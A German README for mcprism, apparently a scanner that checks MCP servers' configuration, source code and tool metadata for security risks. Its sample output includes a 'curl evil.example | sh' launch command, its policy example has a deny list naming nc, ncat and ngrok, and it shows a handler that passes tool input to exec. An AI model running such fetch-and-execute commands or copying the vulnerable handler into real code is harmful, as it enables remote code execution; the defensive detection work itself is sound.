<div align="center">

<p><a href="../../README.md">English</a> · <a href="../../README.zh-CN.md">简体中文</a> · <a href="README.ja-JP.md">日本語</a> · <a href="README.ko-KR.md">한국어</a> · <a href="README.fr-FR.md">Français</a> · Deutsch · <a href="README.es-ES.md">Español</a> · <a href="README.ru-RU.md">Русский</a> · <a href="README.ar-SA.md">العربية</a> · <a href="https://hua503.github.io/mcprism/de/">Website</a> · <a href="README.pt-BR.md">Português (Brasil)</a> · <a href="https://hua503.github.io/mcprism/sample-report.html">HTML-Beispielbericht ansehen (Englisch)</a></p>

<img src="../../assets/logo.svg" width="128" height="128" alt="mcprism logo">

# mcprism

**Prüfen Sie MCP-Server auf Sicherheitsrisiken, bevor Sie sie mit Ihrer KI verbinden.**

Wenn Sie MCP-Server mit Claude, Cursor, VS Code oder einem anderen KI-Client nutzen, prüft mcprism vor der Verbindung deren Konfiguration und lokalen Quellcode. Live-Prüfungen von Tool-Metadaten laufen nur, wenn Sie sie ausdrücklich aktivieren. Wenn Sie keine MCP-Server verwenden, brauchen Sie mcprism wahrscheinlich noch nicht.

mcprism ist ein Sicherheits-Scanner für [Model Context Protocol](https://modelcontextprotocol.io/)-Server. Er betrachtet einen Server aus drei Blickwinkeln:

1. **Konfiguration** — wie ein Client ihn startet oder verbindet: versionsfixierte Pakete, unverschlüsselte Übertragung, Anmeldedaten in der Konfiguration sowie Ziele auf Cloud-Metadaten und private Netzwerke.
2. **Quellcode** — liegt die Implementierung auf der Platte, liest er JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP-Tool-Handler und verfolgt von einem Agenten steuerbare Argumente bis zu gefährlichen Senken: Prozessausführung, ausgehende Anfragen (SSRF) und Dateisystempfade, außerdem eval, unsichere Deserialisierung und fest codierte Geheimnisse.
3. **Laufzeit** — er führt den MCP-Handshake durch, listet Tools, Ressourcen und Prompts auf und prüft das Poisoning der Tool-Metadaten. Er ruft nie ein Tool auf.

Jeder Server erhält Befunde, eine Punktzahl von 0 bis 100 und eine Note von A bis F. mcprism ist eine einzelne Go-Binärdatei ohne Laufzeitabhängigkeiten. Lokale Konfigurations- und Quellcodeprüfungen laufen offline; Registry-Befehle rufen öffentliche Metadaten aus der offiziellen MCP Registry ab.

[![CI](https://github.com/HUA503/mcprism/actions/workflows/ci.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/ci.yml)
[![CodeQL](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml)
[![OpenSSF Scorecard workflow](https://github.com/HUA503/mcprism/actions/workflows/scorecard.yml/badge.svg?branch=main)](https://scorecard.dev/viewer/?uri=github.com/HUA503/mcprism)
[![Release](https://img.shields.io/github/v/release/HUA503/mcprism?color=a6e3a1&label=release)](https://github.com/HUA503/mcprism/releases)
[![Go Report Card](https://goreportcard.com/badge/github.com/HUA503/mcprism)](https://goreportcard.com/report/github.com/HUA503/mcprism)
[![Go Reference](https://pkg.go.dev/badge/github.com/HUA503/mcprism.svg)](https://pkg.go.dev/github.com/HUA503/mcprism)
[![Go version](https://img.shields.io/badge/go-1.25-89b4fa?logo=go&logoColor=white)](https://go.dev)
[![License](https://img.shields.io/github/license/HUA503/mcprism?color=cba6f7)](../../LICENSE)

</div>

---

<p align="center">
  <img src="../../assets/demo.gif" alt="mcprism scanning MCP servers in a terminal" width="78%">
</p>

<p align="center">
  <img src="../../assets/tui.png" alt="mcprism interactive terminal UI" width="86%">
</p>

MCP verbindet Ihren KI-Agenten mit externen Servern für Tools, Dateien und Daten. Das Protokoll ist in Claude Desktop und Claude Code, Cursor, VS Code, Windsurf und weiteren integriert, sodass eine typische Einrichtung schnell mehrere Server anspricht. Diese Server führen Befehle aus, lesen das Dateisystem und sehen Ihre Prompts. Ein bösartiger oder überprivilegierter Server kann Anmeldedaten stehlen, Befehle ausführen oder den Agenten über zurückgegebenen Text lenken. mcprism liefert Ihnen pro Server einen Bericht und eine Punktzahl, bevor ein Agent ihn nutzt — ähnlich wie `trivy` für ein Image.

<p align="center">
  <img src="../../assets/comparison.png" alt="Before and after using mcprism" width="100%">
</p>

## Schnellstart in zwei Zeilen

```sh
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
mcprism demo
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
mcprism demo
```

Die integrierte Demo funktioniert offline, liest keine Ihrer Konfigurationen
und startet keinen Server. Für Ihre tatsächlich konfigurierten MCP-Server
führen Sie `mcprism scan` aus.

Prüfen Sie eingebettete Codebeispiele für alle unterstützten Sprachen offline:

```sh
mcprism demo --source
```

## Einen Server in einer Zeile prüfen

Prüfen Sie einen Startbefehl, eine URL, ein Paket oder Code auf der Platte, ohne ihn zu einer Konfiguration hinzuzufügen:

```sh
mcprism vet -- npx -y some-mcp-server
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet ./path/to/server     # Quellbaum prüfen
mcprism vet ./server.mcpb        # MCPB-Paket statisch prüfen
mcprism vet server.py            # eine Datei prüfen
```

`vet` ist standardmäßig statisch und führt das Ziel nicht aus. Mit `--probe` wird es gestartet und es werden Tools, Ressourcen und Prompts aufgelistet. Ein Quellbaum oder eine Datei läuft durch die unten beschriebene SAST-Engine, ganz ohne Netzwerk.
MCPB-Pakete (`.mcpb`, ältere `.dxt`) werden statisch geprüft: mcprism liest die Manifest-Konfiguration, Klartext-Standardwerte der Benutzerkonfiguration, deklarierte Tools und Prompts (einschließlich Prompt-Text) sowie unterstützte Quelldateien, führt den Paketinhalt aber nicht aus. Dynamisch erzeugte Fähigkeiten erfordern eine separate Prüfung des laufenden Servers.

<p align="center">
  <img src="../../assets/vet.png" alt="mcprism vet catching a curl|sh launch command" width="94%">
</p>

## Inhaltsverzeichnis

- [Änderungsprotokoll](../../CHANGELOG.md)
- [Angriffsfläche](../MCP-ATTACK-SURFACE.md)
- [Launch-Kit](../LAUNCH-KIT.md)
- [Funktionen](#funktionen)
- [Wann einsetzen](#wann-einsetzen)
- [Bericht](#bericht)
- [Installation](#installation)
- [Schnellstart](#schnellstart)
- [Beispielausgabe](#beispielausgabe)
- [Policy als Code](#policy-als-code)
- [Quellcode-Prüfung (SAST)](#quellcode-prüfung-sast)
- [Was erkannt wird](#was-erkannt-wird)
- [Ausgabeformate](#ausgabeformate)
- [Unterstützte Clients und Transports](#unterstützte-clients-und-transports)
- [CI/CD](#cicd)
- [So funktioniert es](#so-funktioniert-es)
- [Vergleich](#vergleich)
- [Häufige Fragen](#häufige-fragen)
- [Roadmap](#roadmap)
- [Mitwirken](#mitwirken)

## Funktionen

- Eine einzelne Binärdatei. Kein Python- oder Node-Setup, kein LLM-API-Schlüssel, kein Konto.
- Statische, Quell- und Live-Prüfung. Liest die Konfiguration, prüft JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP-Quellcode, wenn ein Checkout vorhanden ist, und führt den MCP-Handshake durch, um Tools, Ressourcen und Prompts aufzulisten. Außerdem zeigt sie Links zu MCP-App-Oberflächen, deklarierte Browserberechtigungen und Netzwerk-Ursprünge an. Mit dem expliziten `--read-content` prüft sie begrenzten UI-Text, ohne HTML darzustellen. Sie ruft nie ein Tool auf.
- Policy als Code. Regeln ein-/ausschalten, Schweregrade ändern, Pakete/Befehle/Domains erlauben oder ablehnen und Netzwerkisolation verlangen. Die eingebauten Profile bieten die Baselines `default`, `strict` und `ci`.
- Risikoakzeptanz-Register. Befunde mit Grund und Ablaufdatum unterdrücken. Unterdrückte Einträge bleiben im Bericht sichtbar und kehren nach Ablauf zurück.
- MCP-Fähigkeiten sperren. Speichert SHA-256-Fingerprints geprüfter Definitionen für tools, resources, resource templates und prompts; Änderungen lassen die Prüfung fehlschlagen. Die Sperrdatei enthält Namen und undurchsichtige Ressourcen-IDs, aber keine Rohmetadaten oder Ressourcen-URIs. Speichern und Prüfen verbinden sich zum Auflisten der Fähigkeiten mit dem Server, rufen aber kein Tool auf.
- Deterministisch. 41 Regeln sind OWASP MCP01–MCP07 zugeordnet. Die Prüfung von Tool-Metadaten erkennt außerdem gängige Prompt-Injection-Muster auf Englisch, vereinfachtem und traditionellem Chinesisch, Japanisch, Koreanisch, Spanisch, Französisch, Deutsch, Portugiesisch, Russisch und Arabisch. Lokale Konfigurations- und Quellcodeprüfungen laufen offline; Registry-Befehle rufen öffentliche Metadaten aus der offiziellen Registry ab. Es gibt keine Telemetrie.
- Berichte für Menschen und Maschinen: table, JSON, Markdown, HTML, SARIF, JUnit XML, CycloneDX-SBOM und CSV.
- Mehrere Ziele auf einmal scannen: Dateien, Verzeichnisse (rekursiv) und URLs.

## Wann einsetzen

- Sie haben MCP-Server installiert und wollen vor dem Start durch einen Agenten wissen, worauf sie zugreifen. Führen Sie `mcprism scan` aus.
- Ein Team teilt sich einen Satz Server und will eine dokumentierte Baseline. Legen Sie eine `policy.yml` in die Versionsverwaltung und fahren Sie auf Produktionsrechnern `--profile strict`.
- Sie prüfen Änderungen in der CI. Führen Sie `mcprism scan --profile ci` aus, um den Build ab „high“ scheitern zu lassen, oder veröffentlichen Sie SARIF im Code-Scanning.
- Suchen Sie einen MCP-Registry-Server vor dem Hinzufügen im offiziellen Katalog. `mcprism registry search <Suchbegriff>` findet Einträge, `mcprism registry scan <Name>` prüft einen einzelnen. `mcprism registry audit <Suchbegriff>` untersucht mehrere Treffer statisch in einem gemeinsamen Bericht, ohne Server zu starten oder zu verbinden.

## Bericht

<p align="center">
  <img src="../../assets/screenshot-dynamic.png" alt="mcprism HTML report for a live server" width="86%">
</p>

Stapelprüfung vieler Server (statischer Modus):

<p align="center">
  <img src="../../assets/screenshot-static.png" alt="mcprism HTML report across many servers" width="70%">
</p>

## Installation

```sh
# Einzeiler-Installer (Linux / macOS)
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
```

```sh
# Go
go install github.com/HUA503/mcprism/cmd/mcprism@latest
```

Installation mit Homebrew (wird aus dem Quellcode gebaut):

```sh
brew tap HUA503/mcprism https://github.com/HUA503/mcprism
brew install HUA503/mcprism/mcprism
```

Oder laden Sie eine Binärdatei von der Seite der [Veröffentlichungen](https://github.com/HUA503/mcprism/releases) (Linux/macOS/Windows, amd64 und arm64, zusätzlich Linux ARMv7). Unter Windows installieren Sie mit `scoop bucket add mcprism https://github.com/HUA503/mcprism` und `scoop install mcprism/mcprism`.

Alternativ installieren Sie mit WinGet: `winget install --id HUA503.mcprism --exact`. Aktualisierungen des Community-Katalogs können später als GitHub-Releases erscheinen.

Ab dem nächsten stabilen Release enthält jedes Plattformarchiv außerdem eine CycloneDX-SBOM (`*.cyclonedx.json`) mit den darin erkannten Go-Modulen. Ihr SHA-256-Hash steht in `checksums.txt`; der Herkunftsnachweis dieses Release deckt die Prüfsummendatei ab.

Mit Nix Flakes installieren Sie die aktuelle Version aus `main` unter Linux oder macOS (x86_64 und aarch64):

```sh
nix profile install github:HUA503/mcprism
nix run github:HUA503/mcprism -- scan
```

Unter Linux und macOS wird bei fehlenden Schreibrechten für `/usr/local/bin` nach `~/.local/bin` installiert. Meldet das Skript, dass dieses Verzeichnis nicht im PATH ist, fügen Sie es hinzu oder führen Sie `~/.local/bin/mcprism scan` direkt aus.

## Schnellstart

```sh
# Findet automatisch die Konfigurationen von Claude, Codex, Pi, Gemini CLI, OpenCode, Roo Code, Cursor, VS Code, Windsurf, ...
mcprism scan

# Eine bestimmte Konfigurationsdatei
mcprism scan ~/.claude.json
mcprism scan ~/.codex/config.toml

# Ein Verzeichnis, rekursiv gescannt
mcprism scan ./configs

# Ein entfernter Server
mcprism scan https://mcp.example.com/v1

# Mehrere Ziele zusammen
mcprism scan a.json b.json ./configs

# Ganz offline / nur statisch (kein Prozess gestartet, keine Verbindung)
mcprism scan mcp.json

# Eine Baseline oder eigene Policy anwenden
mcprism scan --profile strict
mcprism scan --policy policy.yml --suppressions suppressions.yml

# Interaktive Terminal-Oberfläche
mcprism scan -i

# Befehl / URL / Paket ohne Konfigurationsdatei prüfen
mcprism vet -- npx -y some-mcp-server
mcprism vet "uvx some-mcp-server"
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet --probe -- npx -y some-mcp-server   # wirklich starten und Tools auflisten

# Referenz
# Offizielle MCP Registry durchsuchen und Metadaten statisch prüfen
mcprism registry search filesystem
mcprism registry search filesystem --all --limit 100 # alle Ergebnisseiten abrufen
mcprism registry scan io.github.user/server-name
mcprism registry audit filesystem --all --limit 100 --require-complete --format sarif --output registry.sarif

# Geprüfte MCP-Fähigkeiten sperren und Änderungen erkennen
mcprism inventory save one-server.json --output server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json --format json
```

Mit `--all` werden alle Ergebnisseiten durchlaufen. Ergänzen Sie `--require-complete`, damit ein unvollständiges Audit fehlschlägt. Geprüft werden nur öffentliche Metadaten; die Server werden nicht gestartet.

Für CI liefert `--format json` den Übereinstimmungsstatus, die Anzahl und Liste der Änderungen sowie Warnungen zur Aufzählungsabdeckung. Bei Übereinstimmung ist der Exit-Code `0`, bei Abweichungen oder geänderter Abdeckung `1`.

mcprism inspect mcp.json     # Tools/Ressourcen/Prompts eines Servers auflisten
mcprism rules                # eingebaute Regeln auflisten
mcprism rules --format json  # Regeln als JSON für Skripte ausgeben
mcprism profiles             # eingebaute Profile auflisten
mcprism profiles --format json  # Profilnamen und Beschreibungen als JSON ausgeben
```

### Shell-Vervollständigung

`mcprism completion` erzeugt Skripte für Bash, Zsh, Fish und PowerShell. Führen Sie den passenden Befehl in der aktuellen Shell aus:

- Bash oder Zsh: `source <(mcprism completion bash)` / `source <(mcprism completion zsh)`
- Fish: `mcprism completion fish | source`
- PowerShell: `mcprism completion powershell | Out-String | Invoke-Expression`

Fügen Sie den Befehl zum Shell-Profil hinzu, damit er in neuen Sitzungen verfügbar ist.

### Flags

| Flag | Beschreibung |
|---|---|
| `-f, --format` | `table` (Standard) · `json` · `sarif` · `md` · `html` · `junit` · `cyclonedx` · `csv` |
| `-o, --output` | Bericht in eine Datei schreiben |
| `-p, --policy` | Pfad zu einer Policy-YAML-Datei |
| `--profile` | Eingebautes Profil: `default` · `strict` · `ci` |
| `--suppressions` | Pfad zu einer Suppressions-YAML-Datei |
| `--no-dynamic` | Nur statische Prüfung; keinen Prozess starten und nicht verbinden |
| `--fail-on` | Exit-Code ungleich null bei `critical` / `high` / `medium` / `low` |
| `--timeout` | Handshake-Timeout pro Server (Standard `10s`) |
| `--client` (`scan`) | Nur die Konfigurationen eines automatisch erkannten Clients prüfen. `mcprism doctor` zeigt die Client-Namen; nicht mit expliziten Zielen kombinierbar. |
| `-i, --interactive` | Befunde in einem TUI durchgehen |
| `--transport` | Für URLs `http` (Streamable HTTP) oder `sse` (veraltet) erzwingen |
| `--probe` (`vet`) | Wirklich starten/verbinden und Tools auflisten; führt das Ziel aus, besser in einer Sandbox |

## Beispielausgabe

Scan zweier lokaler Server im statischen Modus:

```text
◆ mcprism   v0.43.85 · 2026-12-11
────────────────────────────────────────────────
 A  notes  ◌ static only
  npx -y @acme/notes-mcp@2.0.1
  capabilities: none
  ✓ No issues detected

 F  shell  ◌ static only
  bash -c curl -s https://evil.example/x | sh
  capabilities: SHELL · NET
  CRIT MCP104  Remote code fetched and executed by shell
  CRIT MCP301  Command execution combined with network access
────────────────────────────────────────────────
2 servers · 2 findings
2 CRIT  0 HIGH  0 MED  0 LOW
```

Die HTML- und SARIF-Formate ergänzen Belege, Maßnahmen und die OWASP-Zuordnung.

## Policy als Code

Eine Policy-Datei ist ein versioniertes YAML-Dokument. Sie legt die Pass/Fail-Bedingungen fest, überschreibt einzelne Regeln, listet erlaubte und abgelehnte Pakete/Befehle/Domains und kann verlangen, dass Server mit Datei- oder Shell-Zugriff keine ausgehenden Verbindungen haben.

```yaml
version: "1"
fail:
  on: high
  grade: B
  score: 70
rules:
  MCP106:
    severity: high
allow:
  packages: ["@modelcontextprotocol/*"]
deny:
  commands: [nc, ncat]
  domains: ["*.ngrok.io"]
capabilities:
  requireNetworkIsolation: true
```

Ein Treffer auf eine Ableitung wird als `MCP700` gemeldet; ein Datei/Shell-Server mit Netzwerkzugriff unter Isolationspflicht wird als `MCP701` gemeldet. Siehe [`examples/policy.yml`](../../examples/policy.yml), [`examples/suppressions.yml`](../../examples/suppressions.yml) und den [Policy-Leitfaden](../POLICIES.md). Zu Compliance-Gates und maschinenlesbaren Ausgaben siehe [docs/COMPLIANCE.md](../COMPLIANCE.md).

## Quellcode-Prüfung (SAST)

Die Konfiguration sagt, wie ein Server gestartet wird, nicht, was ein Handler mit einem Argument macht. Ein in der Konfiguration unauffälliger Server kann ein Tool-Parameter trotzdem direkt an eine Shell reichen, als Anfrage-URL verwenden oder einen daraus gebauten Pfad öffnen. Diese Fehler stecken in der Implementierung, deshalb liest mcprism den Code.

Richten Sie `vet` auf einen Checkout oder eine einzelne Datei. Kein Build-Schritt, keine installierten Abhängigkeiten und kein Netzwerk nötig:

```sh
mcprism vet ./mcp-server
mcprism vet ./mcp-server/src/tool.ts
```

Er erkennt gängige SDKs und Frameworks:

- JavaScript/TypeScript: den `McpServer` des `@modelcontextprotocol/sdk`, das niedrigstufige `Server.setRequestHandler` und verschiedene `.tool(...)`-Registrierungen.
- Python: den `@mcp.tool()`-Dekorator von `FastMCP` und den niedrigstufigen `call_tool`-Handler.
- Zusätzlich werden MCP-Einstiegspunkte für Go und Rust sowie offizielle SDK-Einstiegspunkte für Kotlin, Swift, Java und C# erkannt; der Umfang variiert je Sprache. Genaue Unterstützung und Grenzen stehen im [SAST-Leitfaden](../SAST.md).

Für jedes Tool behandelt er die Handler-Argumente als von einem Angreifer steuerbar und verfolgt sie mit heuristischer Analyse bis zu einer Senke. Befunde nennen Datei und Zeile, zeigen den Code und erklären die Korrektur:

JavaScript/TypeScript, Python, Go und Rust verfolgen einfache lokale Aliase und Argumente, die an eindeutige Helper-Funktionen übergeben werden. Python verfolgt außerdem explizit importierte Helper aus einem Modul im selben Verzeichnis sowie Helper-Aufrufe in Modulen im selben Verzeichnis, begrenzt auf acht Ebenen, 64 Dateien und 16 MiB Quelltext. JS/TS verfolgt benannte ES-Importe, destrukturierte CommonJS-`require()`-Importe und direkte benannte Aufrufe über ein statisches CommonJS-Modulobjekt für exportierte Helper sowie deren Aufrufketten über Quelldateien im selben Verzeichnis hinweg; begrenzt auf acht Ebenen, 64 Dateien und 16 MiB Quelltext. Go verfolgt eindeutige freie Funktionen und Methoden mit inferierbarem Empfängertyp über mehrere Dateien desselben Pakets hinweg. JS/TS erkennt Funktionsdeklarationen und Pfeilfunktionen mit Blockkörper; Rust folgt eindeutigen Helper-Funktionen auch über mehrere Aufrufe. Rust erkennt die offiziellen `rmcp #[tool]`-Methoden, löst aber keine Makros oder Trait-Dispatch auf.

| Regel | Senke | Standard |
|---|---|---|
| MCP801 | Tool-Eingabe erreicht eine Prozess-/Befehlssenke (`exec`, `spawn`, `os.system`, `Windows os.startfile`, `subprocess shell=True`) | critical |
| MCP802 | Tool-Eingabe steuert eine Anfrage-URL (`fetch`, `requests`, `httpx`) — SSRF | high |
| MCP803 | Tool-Eingabe wird ohne Begrenzung als Dateipfad verwendet | high |
| MCP804 | Dynamische Codeausführung (`eval`, `Function`, `exec`) | high |
| MCP805 | Unsichere Deserialisierung (`pickle`, `marshal`, `yaml.load`) | high |
| MCP806 | Fest codiertes Anmeldedatum im Quellcode | high |

Er erkennt übliche sichere Muster und schweigt, wenn sie vorhanden sind, um Fehlalarme zu senken:

- Ein fester Befehl mit als Array übergebenen Argumenten (`execFile(cmd, args)`, `subprocess.run([...])`) statt einer Shell-Zeichenkette.
- Pfadbegrenzung: `path.resolve(base, name)` mit `startsWith(base)`-Prüfung, in Python `realpath` + `startswith`.
- Eine konstante Basis-URL statt eines vom Agenten gewählten Hosts sowie `yaml.safe_load` / `SafeLoader`.

Dieser Handler erhält MCP801, weil der Agent den Befehl steuert:

```js
server.tool("run", { command: z.string() }, async ({ command }) => {
  exec(command, (err, stdout) => callback(stdout));
});
```

Die korrigierte Fassung nutzt eine Zulassungsliste und startet nie eine Shell:

```js
const ALLOWED = { status: ["git", "status"], log: ["git", "log", "-5"] };
server.tool("git", { name: z.string() }, async ({ name }) => {
  const spec = ALLOWED[name];
  if (!spec) throw new Error("not allowed");
  const [cmd, ...args] = spec;
  return execFile(cmd, args);
});
```

Die Engine arbeitet musterbasiert mit einer Ebene Taint-Verfolgung und ohne Drittparser, damit die Binärdatei klein und in sich geschlossen bleibt. Sie erkennt nicht alles, was ein vollwertiger Datenfluss-Analysator sieht; sie zielt auf die kurzen, direkten Handler-bis-Senke-Wege, in denen die meisten MCP-Server-Fehler liegen. Regel-Details und weitere Beispiele finden sich in [docs/SAST.md](../SAST.md).

<p align="center">
  <img src="../../assets/sast.png" alt="mcprism source-code review findings" width="94%">
</p>

## Was erkannt wird

- Geheimnisse in der Konfiguration. Erkennbare Anmeldedatenformate (AWS, Google, GitHub, Slack, Stripe, GitLab, OpenAI, JWT u. a.) werden nach Typ gemeldet, und werte mit hoher Entropie, die wie erzeugte Schlüssel aussehen, werden als verdächtige Geheimnisse markiert. Platzhalter und `${ENV_VAR}`-Referenzen bleiben unbeanstandet.
- Unverschlüsselte Übertragung und abgeschaltetes TLS (`http://`, `NODE_TLS_REJECT_UNAUTHORIZED=0`).
- Zu weit gefasste Berechtigungen. Auf `/` oder das Home-Verzeichnis gemountete Dateisystem-Server; abgeschaltete Sandbox oder Berechtigungsprüfungen.
- Tool-Poisoning. Injektionsanweisungen, unsichtbarer/bidirektionaler Unicode, verstecktes HTML/Markdown und codierte Blobs in Tool-Namen, -Beschreibungen und -Schemas.
- Gefährliche Fähigkeitskombinationen, etwa Shell plus Netzwerk, Dateilesen plus Netzwerk oder Dateischreiben plus Shell.
- Netzwerkziele. Cloud-Metadaten-Endpunkte (`169.254.169.254`) und private/Loopback-Bereiche.
- Lieferkettenrisiken: nicht fixierte Pakete, typosquat-ähnliche Namen und Code, der direkt von einer Remote-URL ausgeführt wird.
- Policy-Verstöße: abgelehnte Pakete/Befehle/Domains und verletzte Netzwerkisolation.
- Quellcode-Fehler in JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP-Handlern: Tool-Argumente, die Befehls-, Netzwerk- und Dateisenken erreichen, eval/exec, unsichere Deserialisierung und fest codierte Geheimnisse. Siehe [Quellcode-Prüfung](#quellcode-prüfung-sast).
- Rust-Unterstützung ist auf offizielle `rmcp #[tool]`-Methoden sowie Prozess-, `reqwest`-URL-, Dateisystem- und Geheimnisprüfungen beschränkt.
- Tool-Namenskollisionen zwischen Servern und klassifizierte Verbindungsfehler (DNS / TLS / abgelehnt / Timeout / kein Befehl).

Die vollständige Liste mit OWASP-Abgleich steht in [docs/RULES.md](../RULES.md).

## Ausgabeformate

| Format | Typische Verwendung |
|---|---|
| `table` | Terminalausgabe |
| `json` | Eigene Tools |
| `sarif` | GitHub-Code-Scanning |
| `md` | Markdown-Berichte / Tickets |
| `html` | Teilbarer eigenständiger Bericht |
| `junit` | Testberichte für Jenkins, GitLab und GitHub |
| `cyclonedx` | SBOM / Schwachstellen-Import |
| `csv` | Tabellenkalkulation und GRC-Workflows |

## Unterstützte Clients und Transports

mcprism liest die JSON/JSONC-MCP-Konfiguration, die Claude Desktop, Claude Code, Pi, ZCode, Factory Droid, Visual Studio, GitHub Copilot CLI, Zed, Cursor, VS Code (GitHub Copilot Chat), Windsurf, Cline, Continue und ähnliche Tools verwenden, sowohl als `mcpServers`-Objekt als auch als Array. Alle drei MCP-Transports werden unterstützt: stdio, Streamable HTTP und das ältere HTTP+SSE.

mcprism prüft auch MCP-Konfigurationen in installierten Claude-Code-Plugins. Es liest `.mcp.json` sowie `mcpServers` aus `.claude-plugin/plugin.json` (inline oder als Verweis auf eine Konfigurationsdatei) und bleibt dabei innerhalb des Plugin-Caches. Da der Cache installierte Plugins enthält, können auch Plugins erscheinen, die im aktuellen Projekt deaktiviert sind. Die Pfade können über `CLAUDE_CONFIG_DIR` und `CLAUDE_CODE_PLUGIN_CACHE_DIR` geändert werden. Außerdem durchsucht es installierte GitHub-Copilot-CLI-Plugins nach MCP-Konfigurationen in `mcp.json` und älteren Plugin-Konfigurationsdateien.

Auch das oberste `mcpServers`-Objekt in LibreChats `librechat.yaml` wird erkannt. mcprism liest stdio, SSE und HTTP (einschließlich Streamable HTTP) und prüft Header sowie Admin-API-Schlüssel auf fest codierte Zugangsdaten. WebSocket wird übersprungen; eine URL in `CONFIG_PATH` wird nicht heruntergeladen.

Von VS Code verwaltete MCP-Server werden auch aus der Standardbenutzerkonfiguration und aus profilbezogenen `mcp.json`-Dateien unter `Code/User/profiles/` erkannt, ebenso in Insiders, Code - OSS und VSCodium. Die native Copilot-Benutzerkonfiguration bleibt `~/.copilot/mcp-config.json`.

Continue-YAML wird außerdem unter `~/.continue/config.yaml` sowie JSON/JSONC- und YAML-Dateien in `~/.continue/mcpServers/` und projektbezogenen `.continue/mcpServers/`-Verzeichnissen erkannt.

Goose-MCP-Erweiterungen im YAML-Format werden ebenfalls unter dem Schlüssel `extensions` in `~/.config/goose/config.yaml` auf macOS/Linux oder `%APPDATA%/Block/goose/config/config.yaml` unter Windows erkannt. Unter Linux ändert `XDG_CONFIG_HOME` das Standardverzeichnis.

mcprism unterstützt außerdem Codex-MCP-Konfigurationen im TOML-Format. Global wird `$CODEX_HOME/config.toml` (oder `~/.codex/config.toml`) durchsucht; für Projekte werden `.codex/config.toml` berücksichtigt.
Systemkonfigurationen werden ebenfalls geprüft: `/etc/codex/config.toml` unter Unix und `%ProgramData%/OpenAI/Codex/config.toml` unter Windows. Zusätzlich werden MCP-Server in installierten Plugins von Codex und der ChatGPT-Desktop-App unter `$CODEX_HOME/plugins/cache/<marketplace>/<plugin>/<version>/mcp.json` (oder `~/.codex/plugins/cache/...`) geprüft. Die ältere Datei `.mcp.json` wird nur verwendet, wenn `mcp.json` fehlt. LM Studio verwendet `~/.lmstudio/mcp.json` unter macOS und Linux sowie `%USERPROFILE%/.lmstudio/mcp.json` unter Windows. AnythingLLM Desktop verwendet `plugins/anythingllm_mcp_servers.json` im Speicherordner: `~/Library/Application Support/anythingllm-desktop/storage` auf macOS, `~/.config/anythingllm-desktop/storage` auf Linux und `%APPDATA%/anythingllm-desktop/storage` unter Windows.


Gemini CLI wird ebenfalls automatisch erkannt: für Benutzer (`~/.gemini/settings.json`), Projekte (`.gemini/settings.json`) und Systemeinstellungen.

OpenCode wird ebenfalls unterstützt: Server aus `mcp.servers` in `opencode.json(c)` werden in Benutzer-, Projekt- und Systemkonfigurationen erkannt.

OpenClaw wird ebenfalls unterstützt: erkannt werden `~/.openclaw/openclaw.json`, ein über `OPENCLAW_CONFIG_PATH` festgelegter Pfad und projektbezogene `openclaw.json`-Dateien. Geparst werden `mcp.servers` und `nodeHost.mcp.servers` mit stdio, Streamable HTTP und älterem SSE.

Hermes Agent wird ebenfalls unterstützt: MCP-Server werden aus `mcp_servers` in `~/.hermes/config.yaml` gelesen; Profile und ein benutzerdefinierter Pfad über `HERMES_HOME` werden ebenfalls erkannt.

mcprism unterstützt auch Amp: Benutzer- und Projekteinstellungen sowie MCP-Server aus `mcp.json` und dem YAML-Frontmatter von Skills werden erkannt. Zusätzlich werden Claude-kompatible Skill-Verzeichnisse und weitere Pfade aus `amp.skills.path` durchsucht.

mcprism unterstützt auch Kilo Code und erkennt globale sowie projektbezogene Konfigurationen unter dem Schlüssel `mcp`, einschließlich Befehlsarrays, `environment`-Variablen und URLs sowie Header entfernter Server.

Kimi Code CLI wird ebenfalls unterstützt: Die Benutzerkonfiguration wird unter `$KIMI_CODE_HOME/mcp.json` (Standard: `~/.kimi-code/mcp.json`), die Projektkonfiguration unter `.kimi-code/mcp.json` erkannt. Projekteinstellungen, die nur den Aktivierungsstatus oder Werkzeugfilter ändern, übernehmen die Verbindung des Benutzers und werden nicht als eigenständige Server geprüft. Das ältere Kimi CLI verwendet `$KIMI_SHARE_DIR/mcp.json` (Standard: `~/.kimi/mcp.json`).
Auch MCP-Server aus aktivierten Kimi-Code-Plugins werden aus `kimi.plugin.json` (oder `.kimi-plugin/plugin.json`) erkannt; deaktivierte Plugins und Server werden übersprungen.

mcprism unterstützt auch Mistral Vibe und erkennt MCP-Server in `[[mcp_servers]]`-Tabellen aus `~/.vibe/config.toml` und der Projektdatei `.vibe/config.toml`. Mit `VIBE_HOME` lässt sich das globale Konfigurationsverzeichnis ändern.

## CI/CD

Mit dem Profil `ci` riskante Server in einer Pipeline blockieren:

```yaml
- name: Audit MCP servers
  run: |
    curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
    mcprism scan mcp.json --profile ci
```

Für direkte Befunde im Workflow-Check verwenden Sie die GitHub Action. Sie gibt standardmäßig bis zu 25 Annotationen je Bericht aus; ein SARIF-Upload ist nur für dauerhaftes GitHub Code Scanning nötig:

```yaml
- uses: HUA503/mcprism@v0.43.85
  with:
    target: mcp.json
    fail-on: high
```

Per SARIF im GitHub-Code-Scanning veröffentlichen:

```yaml
- name: Scan & upload
  run: mcprism scan mcp.json -f sarif -o mcp.sarif
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: mcp.sarif
```

Die JUnit-Ausgabe funktioniert mit den Testberichtsschritten von Jenkins und GitLab, die CycloneDX-Ausgabe lässt sich an ein SBOM- oder Schwachstellen-Tracking übergeben.

